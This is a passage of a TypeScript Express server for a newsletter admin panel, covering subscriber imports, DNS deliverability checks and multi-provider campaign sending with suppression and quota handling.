  if (rawEntries.length > 5000) {
    res.status(400).json({ error: 'Single import batch exceeds 5,000 rows. Split larger imports into chunks.' });
    return;
  }

  const normalizedEntries = rawEntries.map((item: unknown) => {
    const rec = item && typeof item === 'object' ? (item as Record<string, unknown>) : {};
    return {
      email: String(rec.email ?? ''),
      name: String(rec.name ?? ''),
      tags: Array.isArray(rec.tags) ? rec.tags.map(String) : normalizeTagList(String(rec.tags ?? '')),
    };
  });

  const skipListReturn = Boolean(req.body?.skipListReturn);
  const result = importSubscribersTransactional(normalizedEntries, sourceLabel, batchTags);
  const aggregates = !skipListReturn ? getSubscriberAggregates() : null;
  if (!skipListReturn) {
    broadcastEvent('newsletter_updated', {
      subscribers: result.subscribers,
      ...(aggregates ? { subscriberCounts: aggregates.counts, tagCounts: aggregates.tagCounts } : {}),
    });
  }

  res.status(201).json({
    added: result.added,
    skippedDuplicate: result.skippedDuplicate,
    skippedSuppressed: result.skippedSuppressed,
    rejectedInvalid: result.rejectedInvalid,
    rejectedRows: result.rejectedRows,
    ...(skipListReturn ? {} : { subscribers: result.subscribers }),
    ...(aggregates ? { subscriberCounts: aggregates.counts, tagCounts: aggregates.tagCounts } : {}),
    message: `Imported ${result.added} subscriber${result.added === 1 ? '' : 's'} (${result.skippedDuplicate} duplicates, ${result.skippedSuppressed} suppressed preserved, ${result.rejectedInvalid} invalid rejected).`,
  });
});

app.post('/api/admin/newsletter/subscribers', (req, res) => {
  const rawBulk = String(req.body?.bulkText ?? '').trim();
  const singleEmail = String(req.body?.email ?? '').trim();
  const singleName = String(req.body?.name ?? '').trim();
  const consentSource = String(req.body?.consentSource ?? req.body?.source ?? 'Admin Manual Entry').trim();
  const batchTags = normalizeTagList(req.body?.tags ?? req.body?.batchTags);

  const entries: Array<{ email: string; name: string; tags?: string[] }> = [];
  const invalid: string[] = [];

  if (rawBulk) {
    const parsed = parseSubscriberBulkInput(rawBulk);
    entries.push(...parsed.valid);
    invalid.push(...parsed.invalid);
  } else if (singleEmail) {
    entries.push({ email: singleEmail, name: singleName, tags: batchTags });
  }

  if (entries.length === 0) {
    res.status(400).json({
      error:
        invalid.length > 0
          ? `No valid email addresses found (${invalid[0]}).`
          : 'Please enter at least one valid email address.',
    });
    return;
  }

  const result = importSubscribersTransactional(entries, consentSource, batchTags);
  const aggregates = getSubscriberAggregates();
  broadcastEvent('newsletter_updated', {
    subscribers: result.subscribers,
    subscriberCounts: aggregates.counts,
    tagCounts: aggregates.tagCounts,
  });

  res.status(201).json({
    added: result.added,
    skipped: result.skippedDuplicate + result.skippedSuppressed,
    skippedDuplicate: result.skippedDuplicate,
    skippedSuppressed: result.skippedSuppressed,
    rejectedInvalid: result.rejectedInvalid + invalid.length,
    rejectedRows: result.rejectedRows,
    subscribers: result.subscribers,
    subscriberCounts: aggregates.counts,
    tagCounts: aggregates.tagCounts,
  });
});

app.post('/api/admin/newsletter/import-resend', async (_req, res) => {
  const resendApiKey = (process.env.RESEND_API_KEY || '').trim();
  if (!resendApiKey) {
    res.status(400).json({
      error: 'RESEND_API_KEY is not configured in server Secrets. Add your Resend API key first.',
    });
    return;
  }

  try {
    const headers = { Authorization: `Bearer ${resendApiKey}` };
    const entries: Array<{ email: string; name?: string }> = [];
    let unsubscribedSkipped = 0;

    const collectContacts = (items: unknown[]) => {
      for (const raw of items) {
        if (!raw || typeof raw !== 'object') continue;
        const c = raw as Record<string, unknown>;
        if (c.unsubscribed === true) {
          unsubscribedSkipped += 1;
          continue;
        }
        const email = String(c.email ?? '').trim().toLowerCase();
        if (!email.includes('@')) continue;
        const name = [c.first_name, c.last_name]
          .map((v) => String(v ?? '').trim())
          .filter(Boolean)
          .join(' ');
        entries.push({ email, name });
      }
    };

    const audResp = await fetch('https://api.resend.com/audiences', {
      headers,
      signal: AbortSignal.timeout(8000),
    });

    if (audResp.ok) {
      const audJson = (await audResp.json()) as { data?: Array<{ id?: string }> };
      const audiences = Array.isArray(audJson.data) ? audJson.data : [];
      for (const aud of audiences) {
        if (!aud?.id) continue;
        const cResp = await fetch(
          `https://api.resend.com/audiences/${encodeURIComponent(aud.id)}/contacts`,
          { headers, signal: AbortSignal.timeout(8000) }
        );
        if (cResp.ok) {
          const cJson = (await cResp.json()) as { data?: unknown[] };
          if (Array.isArray(cJson.data)) collectContacts(cJson.data);
        }
      }
    }

    // Fallback to flat Resend Contacts endpoint if no audience contacts were returned
    if (entries.length === 0) {
      const flatResp = await fetch('https://api.resend.com/contacts', {
        headers,
        signal: AbortSignal.timeout(8000),
      });
      if (flatResp.ok) {
        const flatJson = (await flatResp.json()) as { data?: unknown[] };
        if (Array.isArray(flatJson.data)) collectContacts(flatJson.data);
      } else if (!audResp.ok) {
        const errText = await flatResp.text();
        if (flatResp.status === 401 && errText.includes('restricted_api_key')) {
          res.status(400).json({
            error:
              'Your RESEND_API_KEY is restricted to "Sending access" only. Sending emails works, while syncing Resend Contacts requires a "Full access" Resend API key (or import subscribers via File Upload, Paste List, or Single Entry).',
          });
          return;
        }
        res.status(502).json({
          error: `Resend API error (${flatResp.status}): ${errText.slice(0, 180)}`,
        });
        return;
      }
    }

    if (entries.length === 0) {
      res.status(200).json({
        added: 0,
        skipped: 0,
        unsubscribedSkipped,
        totalFetched: 0,
        subscribers: listNewsletterSubscribers(),
        message: 'No active Resend contacts found in your Resend account yet.',
      });
      return;
    }

    const result = addNewsletterSubscribers(entries, 'Resend Contacts Sync');
    const aggregates = getSubscriberAggregates();
    broadcastEvent('newsletter_updated', {
      subscribers: result.subscribers,
      subscriberCounts: aggregates.counts,
      tagCounts: aggregates.tagCounts,
    });

    res.status(200).json({
      added: result.added,
      skipped: result.skipped,
      unsubscribedSkipped,
      totalFetched: entries.length,
      subscribers: result.subscribers,
      subscriberCounts: aggregates.counts,
      tagCounts: aggregates.tagCounts,
      message: `Synced from Resend: ${result.added} added, ${result.skipped} already listed${
        unsubscribedSkipped > 0 ? `, ${unsubscribedSkipped} unsubscribed skipped` : ''
      }.`,
    });
  } catch (err) {
    res.status(502).json({
      error: err instanceof Error ? err.message : 'Failed to fetch contacts from Resend.',
    });
  }
});

app.post('/api/admin/newsletter/import-url', async (req, res) => {
  const rawUrl = String(req.body?.url ?? '').trim();
  const consentSource =
    String(req.body?.consentSource ?? 'Google Drive / External Import').trim().slice(0, 120) ||
    'Google Drive / External Import';

  const check = validatePublicImportUrl(rawUrl);
  if (!check.ok || !check.normalizedUrl) {
    res.status(400).json({ error: check.error || 'Invalid import URL.' });
    return;
  }

  try {
    let currentUrl = check.normalizedUrl;
    let resp: globalThis.Response | null = null;

    for (let hop = 0; hop < 4; hop += 1) {
      resp = await fetch(currentUrl, {
        method: 'GET',
        redirect: 'manual',
        headers: { Accept: 'text/csv, text/plain, application/json;q=0.9, */*;q=0.5' },
        signal: AbortSignal.timeout(8000),
      });

      if (resp.status >= 300 && resp.status < 400) {
        const location = resp.headers.get('location');
        if (!location) break;
        const resolvedNext = new URL(location, currentUrl).toString();
        const nextCheck = validatePublicImportUrl(resolvedNext);
        if (!nextCheck.ok || !nextCheck.normalizedUrl) {
          res.status(400).json({ error: nextCheck.error || 'Blocked redirect target URL.' });
          return;
        }
        currentUrl = nextCheck.normalizedUrl;
        continue;
      }
      break;
    }

    if (!resp || !resp.ok) {
      res.status(400).json({
        error: `Could not fetch subscriber file (HTTP ${resp?.status ?? 502}). Make sure the link is publicly readable ('Anyone with the link').`,
      });
      return;
    }

    const contentType = (resp.headers.get('content-type') || '').toLowerCase();
    const rawBody = await resp.text();
    if (rawBody.length > 2_000_000) {
      res.status(400).json({ error: 'Remote subscriber file exceeds 2 MB limit. Export a smaller CSV instead.' });
      return;
    }

    if (contentType.includes('text/html') && /^\s*<(?:!doctype|html)/i.test(rawBody)) {
      res.status(400).json({
        error:
          'That link returned an HTML sign-in/preview page instead of CSV/JSON. Set Google Drive/Sheets sharing to "Anyone with the link" (Viewer) or download the CSV and click Upload CSV/TXT.',
      });
      return;
    }

    const extracted = extractSubscriberEntriesFromText(rawBody);
    if (extracted.valid.length === 0) {
      res.status(400).json({
        error: 'No valid email addresses were found at that URL.',
      });
      return;
    }

    const result = addNewsletterSubscribers(extracted.valid, consentSource);
    const aggregates = getSubscriberAggregates();
    broadcastEvent('newsletter_updated', {
      subscribers: result.subscribers,
      subscriberCounts: aggregates.counts,
      tagCounts: aggregates.tagCounts,
    });

    res.status(200).json({
      added: result.added,
      skipped: result.skipped,
      invalidCount: extracted.invalidCount,
      unsubscribedSkipped: extracted.unsubscribedSkipped,
      subscribers: result.subscribers,
      subscriberCounts: aggregates.counts,
      tagCounts: aggregates.tagCounts,
      message: `Imported ${result.added} subscriber${result.added === 1 ? '' : 's'} from URL${
        result.skipped > 0 ? ` (${result.skipped} already listed)` : ''
      }.`,
    });
  } catch (err) {
    res.status(502).json({
      error: err instanceof Error ? err.message : 'Failed to fetch subscribers from URL.',
    });
  }
});

app.patch('/api/admin/newsletter/subscribers/:id', (req, res) => {
  const status = req.body?.status;
  const reason = String(req.body?.reason ?? '').trim().slice(0, 240);
  const allowed: SubscriberStatus[] = [
    'pending',
    'subscribed',
    'unsubscribed',
    'bounced',
    'complained',
  ];
  if (!allowed.includes(status)) {
    res.status(400).json({ error: 'Invalid subscriber status.' });
    return;
  }

  const updated = updateNewsletterSubscriberStatus(req.params.id, status, reason);
  if (!updated) {
    res.status(404).json({ error: 'Subscriber not found.' });
    return;
  }

  const subscribers = listNewsletterSubscribers(500);
  const aggregates = getSubscriberAggregates();
  broadcastEvent('newsletter_updated', {
    subscribers,
    subscriberCounts: aggregates.counts,
    tagCounts: aggregates.tagCounts,
  });
  res.json({
    subscriber: updated,
    subscribers,
    subscriberCounts: aggregates.counts,
    tagCounts: aggregates.tagCounts,
  });
});

app.delete('/api/admin/newsletter/subscribers/:id', (req, res) => {
  const deleted = deleteNewsletterSubscriber(req.params.id);
  if (!deleted) {
    res.status(404).json({ error: 'Subscriber not found.' });
    return;
  }
  const subscribers = listNewsletterSubscribers(500);
  const aggregates = getSubscriberAggregates();
  broadcastEvent('newsletter_updated', {
    subscribers,
    subscriberCounts: aggregates.counts,
    tagCounts: aggregates.tagCounts,
  });
  res.json({
    ok: true,
    subscribers,
    subscriberCounts: aggregates.counts,
    tagCounts: aggregates.tagCounts,
  });
});

function parseDohTxtData(raw: string): string {
  const parts = Array.from(raw.matchAll(/"((?:[^"\\]|\\.)*)"/g)).map((m) =>
    m[1].replace(/\\"/g, '"')
  );
  if (parts.length > 0) return parts.join('');
  return raw.replace(/^"|"$/g, '').trim();
}

async function queryDnsRecords(
  hostname: string,
  rrType: 'TXT' | 'MX'
): Promise<{ records: string[]; error?: string }> {
  try {
    const dohUrl = `https://cloudflare-dns.com/dns-query?name=${encodeURIComponent(hostname)}&type=${rrType}`;
    const resp = await fetch(dohUrl, {
      headers: { Accept: 'application/dns-json' },
      signal: AbortSignal.timeout(5000),
    });
    if (resp.ok) {
      const json = (await resp.json()) as {
        Status?: number;
        Answer?: Array<{ type?: number; data?: string }>;
      };
      const expectedType = rrType === 'TXT' ? 16 : 15;
      const answers = Array.isArray(json.Answer) ? json.Answer : [];
      const parsed = answers
        .filter((a) => a.type === expectedType && typeof a.data === 'string')
        .map((a) => (rrType === 'TXT' ? parseDohTxtData(a.data!) : String(a.data!).trim()))
        .filter(Boolean);
      return { records: parsed };
    }
  } catch {
    // Fall through to system DNS resolver
  }

  try {
    if (rrType === 'TXT') {
      const chunks = await dnsPromises.resolveTxt(hostname);
      return { records: chunks.map((parts) => parts.join('')) };
    }
    const mxRows = await dnsPromises.resolveMx(hostname);
    return {
      records: mxRows
        .sort((a, b) => a.priority - b.priority)
        .map((r) => `${r.priority} ${r.exchange}`),
    };
  } catch (err) {
    const code = (err as { code?: string })?.code;
    if (code === 'ENODATA' || code === 'ENOTFOUND' || code === 'NXDOMAIN') {
      return { records: [] };
    }
    return {
      records: [],
      error: err instanceof Error ? err.message : 'DNS query failed',
    };
  }
}

app.get('/api/admin/newsletter/quota', (_req, res) => {
  res.json({
    resendQuota: getResendUsage24h(),
    mailerPolicy: getMailerRoutingPolicy(),
    checkedAt: new Date().toISOString(),
  });
});

app.get('/api/admin/newsletter/mailer-policy', (_req, res) => {
  res.json({
    mailerPolicy: getMailerRoutingPolicy(),
    resendQuota: getResendUsage24h(),
  });
});

app.put('/api/admin/newsletter/mailer-policy', async (req, res) => {
  const authCheck = await verifyAdminRequest(req);
  if (!authCheck.authorized) {
    res.status(401).json({ error: 'Admin authentication required.' });
    return;
  }
  if (authCheck.user && authCheck.user.role === 'sender') {
    res.status(403).json({
      error: 'Only Admin or Owner accounts can modify Mailer Controls and Warm-Up limits.',
    });
    return;
  }
  const body = (req.body ?? {}) as Record<string, unknown>;
  const payload =
    body.mailerPolicy && typeof body.mailerPolicy === 'object' ? body.mailerPolicy : body;
  const mailerPolicy = saveMailerRoutingPolicy(payload);
  res.json({
    ok: true,
    mailerPolicy,
    resendQuota: getResendUsage24h(),
    message: 'Mailer routing controls and warm-up caps saved.',
  });
});

app.post('/api/admin/newsletter/providers/check', async (_req, res) => {
  const providers = await probeEmailProvidersHealth(getProcessEmailProviderConfig());
  res.json({
    checkedAt: new Date().toISOString(),
    providers,
  });
});

app.post('/api/admin/newsletter/deliverability-check', async (req, res) => {
  const rawDomain = String(req.body?.domain ?? req.body?.fromEmail ?? '').trim();
  const domainCheck = validateEmailDomainName(rawDomain);
  if (!domainCheck.ok || !domainCheck.domain || !domainCheck.rootDomain) {
    res.status(400).json({ error: domainCheck.error || 'Please provide a valid sending domain or email address.' });
    return;
  }

  const { domain, rootDomain, isSubdomain = false } = domainCheck;
  const fromEmail = String(req.body?.fromEmail ?? '').trim().slice(0, 160);
  const replyTo = String(req.body?.replyTo ?? '').trim().slice(0, 160);
  const subject = String(req.body?.subject ?? '').trim().slice(0, 200);
  const bodyText = String(req.body?.bodyText ?? '').trim().slice(0, 20000);
  const physicalAddress = String(req.body?.physicalAddress ?? '').trim().slice(0, 300);

  const [
    domainTxtRes,
    sendTxtRes,
    sendMxRes,
    domainMxRes,
    dmarcDomainRes,
    dmarcRootRes,
    dkimRes,
    rootTxtRes,
    resendDomainInfo,
  ] = await Promise.all([
    queryDnsRecords(domain, 'TXT'),
    queryDnsRecords(`send.${domain}`, 'TXT'),
    queryDnsRecords(`send.${domain}`, 'MX'),
    queryDnsRecords(domain, 'MX'),
    queryDnsRecords(`_dmarc.${domain}`, 'TXT'),
    isSubdomain ? queryDnsRecords(`_dmarc.${rootDomain}`, 'TXT') : Promise.resolve({ records: [] as string[] }),
    queryDnsRecords(`resend._domainkey.${domain}`, 'TXT'),
    isSubdomain ? queryDnsRecords(rootDomain, 'TXT') : Promise.resolve({ records: [] as string[] }),
    (async () => {
      const resendApiKey = (process.env.RESEND_API_KEY || '').trim();
      if (!resendApiKey) {
        return { configured: false, found: false };
      }
      try {
        const resp = await fetch('https://api.resend.com/domains', {
          headers: { Authorization: `Bearer ${resendApiKey}` },
          signal: AbortSignal.timeout(5000),
        });
        if (!resp.ok) {
          const errBody = await resp.text().catch(() => '');
          if (resp.status === 401 && errBody.includes('restricted_api_key')) {
            return { configured: true, found: false, error: 'restricted_api_key' };
          }
          return { configured: true, found: false, error: `HTTP ${resp.status}` };
        }
        const json = (await resp.json()) as {
          data?: Array<{ name?: string; status?: string; region?: string }>;
        };
        const domains = Array.isArray(json.data) ? json.data : [];
        const match =
          domains.find((d) => String(d.name ?? '').toLowerCase() === domain) ||
          domains.find((d) => String(d.name ?? '').toLowerCase() === rootDomain);
        if (!match) {
          return { configured: true, found: false };
        }
        return {
          configured: true,
          found: true,
          name: match.name,
          status: match.status,
          region: match.region,
        };
      } catch (err) {
        return {
          configured: true,
          found: false,
          error: err instanceof Error ? err.message : 'Resend lookup failed',
        };
      }
    })(),
  ]);

  const dnsErrors = [
    domainTxtRes.error,
    sendTxtRes.error,
    dmarcDomainRes.error,
    dkimRes.error,
  ].filter(Boolean);

  const report = evaluateDeliverabilityRecords({
    domain,
    rootDomain,
    isSubdomain,
    fromEmail,
    replyTo,
    subject,
    bodyText,
    physicalAddress,
    dns: {
      domainTxt: domainTxtRes.records,
      sendSubdomainTxt: sendTxtRes.records,
      sendSubdomainMx: sendMxRes.records,
      domainMx: domainMxRes.records,
      dmarcDomainTxt: dmarcDomainRes.records,
      dmarcRootTxt: dmarcRootRes.records,
      dkimTxt: dkimRes.records,
      rootTxt: rootTxtRes.records,
      dnsLookupError: dnsErrors.length >= 3 ? dnsErrors[0] : undefined,
    },
    resendDomain: resendDomainInfo,
  });

  res.json({ report });
});

function parseCampaignPayload(body: Record<string, unknown>) {
  const mode = body.mode === 'test' ? 'test' : 'broadcast';
  const campaignType: 'newsletter' | 'promotion' =
    body.campaignType === 'promotion' ? 'promotion' : 'newsletter';
  const fromName = String(body.fromName ?? REQUIRED_FROM_NAME).trim().slice(0, 120) || REQUIRED_FROM_NAME;
  const fromEmail =
    String(body.fromEmail ?? '').trim().toLowerCase().slice(0, 160) || REQUIRED_FROM_EMAIL;
  const replyTo =
    String(body.replyTo ?? '').trim().toLowerCase().slice(0, 160) || REQUIRED_REPLY_TO_EMAIL;
  const subject = String(body.subject ?? '').trim().slice(0, 200);
  const previewText = String(body.previewText ?? '').trim().slice(0, 200);
  const bodyText = String(body.bodyText ?? '').trim().slice(0, 20000);
  const ctaLabel = String(body.ctaLabel ?? '').trim().slice(0, 60);
  const ctaUrl = String(body.ctaUrl ?? '').trim().slice(0, 400);
  const physicalAddress = String(body.physicalAddress ?? '').trim().slice(0, 300);
  const audienceTag = String(body.audienceTag ?? '').trim().toLowerCase().slice(0, 64);
  const delayMs = Math.min(3000, Math.max(250, Number(body.batchDelayMs ?? 600) || 600));
  const rawTestInput = (body.testEmails ?? body.testEmail ?? '') as string | string[];
  const providerRoute = parsePreferredEmailRoute(body.providerRoute ?? body.provider);
  return {
    mode,
    campaignType,
    fromName,
    fromEmail,
    replyTo,
    subject,
    previewText,
    bodyText,
    ctaLabel,
    ctaUrl,
    physicalAddress,
    audienceTag,
    delayMs,
    rawTestInput,
    providerRoute,
  };
}

app.post('/api/admin/newsletter/campaigns/prepare', (req, res) => {
  const providerConfig = getProcessEmailProviderConfig();
  if (!hasAnyEmailProviderConfigured(providerConfig)) {
    res.status(500).json({
      error:
        'No email provider API key is configured in server Secrets (set RESEND_API_KEY, BREVO_API_KEY, ELASTICEMAIL_API_KEY, MAILERSEND_API_KEY, MAILTRAP_API_KEY, or MAILGUN_API_KEY).',
    });
    return;
  }
  if (!getUnsubscribeSecret()) {
    res.status(500).json({ error: 'UNSUBSCRIBE_SECRET is not configured in server Secrets.' });
    return;
  }

  const parsed = parseCampaignPayload((req.body ?? {}) as Record<string, unknown>);
  const domainCheck = validateSendingSubdomainEmail(parsed.fromEmail);
  if (!domainCheck.ok || !domainCheck.email) {
    res.status(400).json({ error: domainCheck.error });
    return;
  }
  if (!/^[^\s@]+@[^\s@]+\.[^\s@]{2,}$/.test(parsed.replyTo)) {
    res.status(400).json({ error: 'Please provide a valid Reply-To email address.' });
    return;
  }
  if (!parsed.subject || !parsed.bodyText) {
    res.status(400).json({ error: 'Subject line and message body are required.' });
    return;
  }

  const rawRecipients = listActiveSendableSubscribers(parsed.audienceTag);
  if (rawRecipients.length === 0) {
    res.status(400).json({ error: 'No active subscribed contacts matched your audience filter.' });
    return;
  }

  const excludeFlagged = (req.body as Record<string, unknown> | undefined)?.excludeFlagged !== false;
  const blacklist = listEmailBlacklist();
  const preCheck = evaluateRecipientsPreDispatch({
    recipients: rawRecipients,
    blacklist,
    audienceTag: parsed.audienceTag,
  });
  const blockedIdSet = new Set(preCheck.blockedRecipientIds);
  const recipients = excludeFlagged
    ? rawRecipients.filter((r) => !blockedIdSet.has(r.id))
    : rawRecipients;
  const preDispatchExcludedCount = rawRecipients.length - recipients.length;

  if (recipients.length === 0) {
    res.status(400).json({
      error: `All ${rawRecipients.length} active recipients were flagged by the pre-dispatch spam & bounce check (invalid syntax, disposable domains, or blacklisted). Review or clean your list before sending.`,
      preDispatchExcludedCount,
      preCheckCounts: preCheck.counts,
    });
    return;
  }

  const configuredProviders = getConfiguredEmailProviders(providerConfig);
  const initialProvider =
    parsed.providerRoute === 'auto'
      ? configuredProviders.length > 1
        ? 'multi'
        : configuredProviders[0] ?? 'resend'
      : parsed.providerRoute;

  const campaign = recordNewsletterCampaign({
    fromName: parsed.fromName,
    fromEmail: domainCheck.email,
    replyTo: parsed.replyTo,
    subject: parsed.subject,
    previewText: parsed.previewText,
    bodyText: parsed.bodyText,
    physicalAddress: parsed.physicalAddress,
    audienceTag: parsed.audienceTag,
    recipientCount: recipients.length,
    sentCount: 0,
    failedCount: 0,
    provider: initialProvider,
    status: 'sending',
    errorSummary: '',
  });

  broadcastEvent('newsletter_updated', { campaigns: listNewsletterCampaigns() });

  res.status(201).json({
    campaignId: campaign.id,
    campaign,
    recipientIds: recipients.map((r) => r.id),
    totalRecipients: recipients.length,
    preDispatchExcludedCount,
  });
});

app.post('/api/admin/newsletter/campaigns/send-batch', async (req, res) => {
  const providerConfig = getProcessEmailProviderConfig();
  if (!hasAnyEmailProviderConfigured(providerConfig)) {
    res.status(500).json({
      error:
        'No email provider API key is configured in server Secrets (set RESEND_API_KEY, BREVO_API_KEY, ELASTICEMAIL_API_KEY, MAILERSEND_API_KEY, MAILTRAP_API_KEY, or MAILGUN_API_KEY).',
    });
    return;
  }
  const unsubSecret = getUnsubscribeSecret();
  if (!unsubSecret) {
    res.status(500).json({ error: 'UNSUBSCRIBE_SECRET is not configured in server Secrets.' });
    return;
  }

  const body = (req.body ?? {}) as Record<string, unknown>;
  const campaignId = String(body.campaignId ?? '').trim();
  const recipientIds = Array.isArray(body.recipientIds)
    ? body.recipientIds.map(String).slice(0, 100)
    : [];

  if (!campaignId || recipientIds.length === 0) {
    res.status(400).json({ error: 'campaignId and recipientIds are required.' });
    return;
  }

  const parsed = parseCampaignPayload(body);
  const domainCheck = validateSendingSubdomainEmail(parsed.fromEmail);
  if (!domainCheck.ok || !domainCheck.email) {
    res.status(400).json({ error: domainCheck.error });
    return;
  }

  const excludeFlagged = body.excludeFlagged !== false;
  const preflightQuota = getResendUsage24h();
  const totalRemainingQuota = (preflightQuota.configuredProviders ?? []).reduce(
    (sum, id) => sum + Math.max(0, preflightQuota.providers?.[id]?.remainingLast24h ?? 0),
    0
  );
  if (parsed.providerRoute === 'auto' && totalRemainingQuota <= 0) {
    const quotaMsg = `Combined daily quota reached across ${(preflightQuota.configuredProviders ?? [])
      .map((id) => `${EMAIL_PROVIDER_META[id].label} (${EMAIL_PROVIDER_META[id].dailyLimit}/d)`)
      .join(' + ')}. Remaining recipients paused cleanly.`;
    res.json({
      sentCount: 0,
      failedCount: 0,
      suppressedSkipped: 0,
      dailyQuotaExceeded: true,
      providersUsed: [],
      resendQuota: preflightQuota,
      errors: [quotaMsg],
      campaign: null,
    });
    return;
  }

  // Re-check hard SQL suppression + pre-dispatch hygiene immediately before sending each batch
  const activeBatchRaw = listActiveSendableSubscribers(parsed.audienceTag, recipientIds);
  const blacklistIndex = excludeFlagged ? buildBlacklistIndex(listEmailBlacklist()) : buildBlacklistIndex([]);
  const activeBatch = excludeFlagged
    ? activeBatchRaw.filter((s) => {
        const flagged = evaluateSingleRecipientPreDispatch(s, blacklistIndex);
        return !(flagged && flagged.severity === 'block');
      })
    : activeBatchRaw;
  const suppressedSkipped = recipientIds.length - activeBatch.length;

  if (activeBatch.length === 0) {
    res.json({ sentCount: 0, failedCount: 0, suppressedSkipped, resendQuota: preflightQuota });
    return;
  }

  const providerAllocations = parseProviderAllocations(body.providerAllocations);
  const result = await dispatchWithProviderOverflow({
    env: providerConfig,
    quotaStatus: preflightQuota,
    preferredRoute: parsed.providerRoute,
    mailerPolicy: getMailerRoutingPolicy(),
    providerAllocations,
    unsubSecret,
    campaignId,
    recipients: activeBatch.map((s) => ({
      id: s.id,
      email: s.email,
      name: s.name,
      waveTag: (s.tags ?? []).find((t) => /^wave[-_]\d+$/i.test(t)) || parsed.audienceTag || '',
    })),
    fromName: parsed.fromName,
    fromEmail: domainCheck.email,
    replyTo: parsed.replyTo,
    subject: parsed.subject,
    previewText: parsed.previewText,
    bodyText: parsed.bodyText,
    physicalAddress: parsed.physicalAddress,
    campaignType: parsed.campaignType,
    ctaLabel: parsed.ctaLabel,
    ctaUrl: parsed.ctaUrl,
    waveTag: parsed.audienceTag,
    isTest: false,
    delayMs: parsed.delayMs,
  });

  const logsToPersist = result.dailyQuotaExceeded
    ? result.logs.filter((l) => l.status === 'sent')
    : result.logs;
  if (logsToPersist.length > 0) {
    recordSendLogsAndStats(logsToPersist);
  }
  const batchProvider =
    result.providersUsed.length > 1
      ? 'multi'
      : result.providersUsed[0];
  const recordedFailedDelta = result.dailyQuotaExceeded ? 0 : result.failedCount;
  const campaign = updateNewsletterCampaignProgress(
    campaignId,
    result.sentCount,
    recordedFailedDelta,
    'sending',
    result.errors.join('; '),
    batchProvider
  );

  res.json({
    sentCount: result.sentCount,
    failedCount: recordedFailedDelta,
    suppressedSkipped,
    dailyQuotaExceeded: Boolean(result.dailyQuotaExceeded),
    providersUsed: result.providersUsed,
    providerCounts: result.providerCounts ?? {},
    resendQuota: addSentLogsToQuotaStatus(preflightQuota, result.logs),
    errors: result.errors,
    campaign,
  });
});

app.post('/api/admin/newsletter/campaigns/complete', (req, res) => {
  const campaignId = String(req.body?.campaignId ?? '').trim();
  if (!campaignId) {
    res.status(400).json({ error: 'campaignId is required.' });
    return;
  }
  const existing = listNewsletterCampaigns().find((c) => c.id === campaignId);
  if (!existing) {
    res.status(404).json({ error: 'Campaign not found.' });
    return;
  }
  const finalStatus =
    existing.failedCount === 0 && existing.sentCount > 0
      ? 'sent'
      : existing.sentCount > 0
      ? 'partial'
      : 'failed';
  const updated = updateNewsletterCampaignProgress(campaignId, 0, 0, finalStatus);
  broadcastEvent('newsletter_updated', {
    campaigns: listNewsletterCampaigns(),
    subscribers: listNewsletterSubscribers(),
    sendLogs: listNewsletterSendLogs(150),
  });
  res.json({ campaign: updated });
});

app.post('/api/admin/newsletter/campaigns/:id/retry-failed', async (req, res) => {
  const providerConfig = getProcessEmailProviderConfig();
  if (!hasAnyEmailProviderConfigured(providerConfig)) {
    res.status(500).json({ error: 'No email provider API key is configured in server Secrets.' });
    return;
  }
  const unsubSecret = getUnsubscribeSecret();
  if (!unsubSecret) {
    res.status(500).json({ error: 'UNSUBSCRIBE_SECRET is not configured in server Secrets.' });
    return;
  }
  const campaignId = String(req.params.id ?? '').trim();
  const campaign = getNewsletterCampaignById(campaignId);
  if (!campaign) {
    res.status(404).json({ error: 'Campaign not found.' });
    return;
  }

  const failedRecipients = listFailedRecipientsForCampaign(campaignId);
  if (failedRecipients.length === 0) {
    res.status(400).json({ error: 'No retryable failed active recipients remain on this campaign.' });
    return;
  }

  const preferredRoute = parsePreferredEmailRoute(req.body?.providerRoute ?? 'auto');
  const blacklistIndex = buildBlacklistIndex(listEmailBlacklist());
  const eligible = failedRecipients.filter((r) => {
    const flagged = evaluateSingleRecipientPreDispatch(
      {
        id: r.id,
        email: r.email,
        name: r.name,
        tags: r.waveTag ? [r.waveTag] : [],
      },
      blacklistIndex
    );
    return !(flagged && flagged.severity === 'block');
  });

  if (eligible.length === 0) {
    res.status(400).json({ error: 'All failed recipients are currently suppressed or blacklisted.' });
    return;
  }

  const result = await dispatchWithProviderOverflow({
    env: providerConfig,
    quotaStatus: getResendUsage24h(),
    preferredRoute,
    mailerPolicy: getMailerRoutingPolicy(),
    unsubSecret,
    campaignId,
    recipients: eligible,
    fromName: campaign.fromName || REQUIRED_FROM_NAME,
    fromEmail: campaign.fromEmail || REQUIRED_FROM_EMAIL,
    replyTo: campaign.replyTo || REQUIRED_REPLY_TO_EMAIL,
    subject: campaign.subject,
    previewText: campaign.previewText,
    bodyText: campaign.bodyText,
    physicalAddress: campaign.physicalAddress,
    campaignType: 'newsletter',
    ctaLabel: '',
    ctaUrl: '',
    waveTag: campaign.audienceTag,
    isTest: false,
    delayMs: 600,
  });

  const updatedCampaign = applyCampaignRetryOutcome(
    campaignId,
    result.logs,
    result.providersUsed,
    result.errors
  );
  const campaigns = listNewsletterCampaigns();
  const sendLogs = listNewsletterSendLogs(300);
  const resendQuota = getResendUsage24h();

  broadcastEvent('newsletter_updated', {
    campaigns,
    sendLogs,
    resendQuota,
    subscribers: listNewsletterSubscribers(500),
  });

  res.json({
    sentCount: result.sentCount,
    failedCount: result.failedCount,
    dailyQuotaExceeded: Boolean(result.dailyQuotaExceeded),
    providersUsed: result.providersUsed,
    providerCounts: result.providerCounts ?? {},
    errors: result.errors,
    campaign: updatedCampaign,
    campaigns,
    sendLogs,
    resendQuota,
    message:
      result.sentCount > 0
        ? `Retried failed recipients: ${result.sentCount} recovered${result.failedCount > 0 ? `, ${result.failedCount} still failing` : ''}.`
        : result.errors[0] || 'Retry failed did not recover any recipients.',
  });
});

app.post('/api/admin/newsletter/send', async (req, res) => {
  const providerConfig = getProcessEmailProviderConfig();
  if (!hasAnyEmailProviderConfigured(providerConfig)) {
    res.status(500).json({
      error:
        'No email provider API key is configured in server Secrets. Set RESEND_API_KEY, BREVO_API_KEY, ELASTICEMAIL_API_KEY, MAILERSEND_API_KEY, MAILTRAP_API_KEY, or MAILGUN_API_KEY to send campaigns.',
    });
    return;
  }

  const parsed = parseCampaignPayload((req.body ?? {}) as Record<string, unknown>);
  const unsubSecret = getUnsubscribeSecret();
  if (parsed.mode !== 'test' && !unsubSecret) {
    res.status(500).json({
      error:
